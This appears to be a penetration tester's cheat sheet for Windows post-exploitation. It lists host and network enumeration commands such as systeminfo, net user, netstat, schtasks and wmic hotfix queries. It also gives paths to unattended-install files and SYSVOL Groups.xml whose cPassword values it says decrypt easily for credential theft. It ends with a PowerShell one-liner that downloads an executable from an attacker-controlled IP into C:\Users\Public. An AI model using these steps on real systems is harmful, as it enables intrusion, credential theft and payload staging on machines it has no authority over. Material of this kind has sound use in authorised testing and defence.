## Information Gathering

OS Version
```
C:\Windows\system32> systeminfo | findstr /B /C:"OS Name" /C:"OS Version"
```

Hostname
```
C:\Windows\system32> hostname
sekr3tb0x
```

what user we are connected as
```
C:\Windows\system32> echo %username%
user1
```

List user accounts
```
C:\Windows\system32> net users
```

**Find out more about said users**
```
C:\Windows\system32> net user user1

User name                    user1
Full Name
Comment
User's comment
Country code                 000 (System Default)
Account active               Yes
Account expires              Never

Password last set            1/11/2014 7:47:14 PM
Password expires             Never
Password changeable          1/11/2014 7:47:14 PM
Password required            Yes
User may change password     Yes

Workstations allowed         All
Logon script
User profile
Home directory
Last logon                   1/11/2014 8:05:09 PM

Logon hours allowed          All

Local Group Memberships      *Users
Global Group memberships     *None
The command completed successfully.
```

Find out interfaces
```
C:\Windows\system32> ipconfig /all
```

Find out routes
```
C:\Windows\system32> route print
```

arp -A displays the ARP (Address Resolution Protocol) cache table for all available interfaces.
```
C:\Windows\system32> arp -A
```

active network connections
```
C:\Windows\system32> netstat -ano
```
The following two netsh commands are examples of commands that are not universal across OS/SP. The netsh
firewall commands are only available from XP SP2 and upwards.
```
C:\Windows\system32> netsh firewall show state
C:\Windows\system32> netsh firewall show config
```

This will display verbose output for all scheduled tasks, below you can see sample output for a
single task.
```
C:\Windows\system32> schtasks /query /fo LIST /v
```

The following command links running processes to started services.
```
C:\Windows\system32> tasklist /SVC
```

The following command shows services that are started
```
C:\Windows\system32> net start
```

WMIC
```
C:\Windows\system32> wmic /?

# List of hotfixes
C:\Windows\system32> wmic qfe get Caption,Description,HotFixID,InstalledOn

# Pull just KBs
C:\Windows\system32> wmic qfe get Caption,Description,HotFixID,InstalledOn | findstr /C:"KB.." /C:"KB.."
```

## Configuration Files
```
c:\sysprep.inf
c:\sysprep\sysprep.xml
%WINDIR%\Panther\Unattend\Unattended.xml
%WINDIR%\Panther\Unattended.xml
```

When the box you compromise is connected to a domain it is well worth looking for the Groups.xml file which is stored in SYSVOL. Any authenticated user will have read access to this file. The password in the xml file is "obscured" from the casual user by encrypting it with AES, I say obscured because the static key is published on the msdn website allowing for easy decryption of the stored value. In addition to Groups.xml several other policy preference files can have the optional "cPassword" attribute set:
 
```
Services\Services.xml: Element-Specific Attributes
ScheduledTasks\ScheduledTasks.xml: Task Inner Element, TaskV2 Inner Element, ImmediateTaskV2 Inner Element
Printers\Printers.xml: SharedPrinter Element
Drives\Drives.xml: Element-Specific Attributes
DataSources\DataSources.xml: Element-Specific Attributes
```

## Powershell

### Download a file
```
powershell -c (new-object System.Net.WebClient).DownloadFile('http://10.11.0.180/beth.exe','C:\Users\Public\beth.exe')
```